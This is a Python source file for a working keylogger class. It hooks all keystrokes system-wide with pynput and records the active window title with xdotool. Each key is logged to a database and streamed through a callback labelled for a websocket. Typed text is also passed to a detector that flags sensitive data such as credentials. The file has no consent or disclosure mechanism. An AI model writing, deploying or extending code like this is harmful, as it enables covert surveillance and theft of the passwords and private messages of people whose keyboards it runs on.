import threading
import subprocess
import datetime
from pynput import keyboard
from .database import log_keystroke
from .detector import SensitiveDataDetector

class KeyLogger:
    def __init__(self, on_keystroke_cb=None, on_detection_cb=None):
        self.listener = None
        self.is_running = False
        self.detector = SensitiveDataDetector()
        self.on_keystroke_cb = on_keystroke_cb
        self.on_detection_cb = on_detection_cb

    def get_active_window(self):
        try:
            result = subprocess.run(['xdotool', 'getactivewindow', 'getwindowname'], 
                                    capture_output=True, text=True, timeout=1)
            return result.stdout.strip()
        except Exception:
            return "Unknown Window"

    def format_key(self, key):
        try:
            return key.char
        except AttributeError:
            if key == keyboard.Key.space:
                return "[SPACE]"
            elif key == keyboard.Key.enter:
                return "[ENTER]"
            elif key == keyboard.Key.backspace:
                return "[BACKSPACE]"
            elif key == keyboard.Key.tab:
                return "[TAB]"
            else:
                return f"[{str(key).replace('Key.', '').upper()}]"

    def on_press(self, key):
        if not self.is_running:
            return False

        char = self.format_key(key)
        if char is None:
            return
            
        timestamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        window_title = self.get_active_window()

        # Log to database
        log_keystroke(timestamp, char, window_title)

        # Build key data
        key_data = {
            'timestamp': timestamp,
            'key': char,
            'window': window_title
        }

        # Callback for websocket
        if self.on_keystroke_cb:
            self.on_keystroke_cb(key_data)

        # Detect sensitive data
        detections = self.detector.add_keystroke(char, window_title)
        if detections and self.on_detection_cb:
            for det in detections:
                self.on_detection_cb(det)

    def start(self):
        if self.is_running:
            return
        self.is_running = True
        self.listener = keyboard.Listener(on_press=self.on_press)
        self.listener.start()

    def stop(self):
        self.is_running = False
        if self.listener:
            self.listener.stop()
            self.listener = None
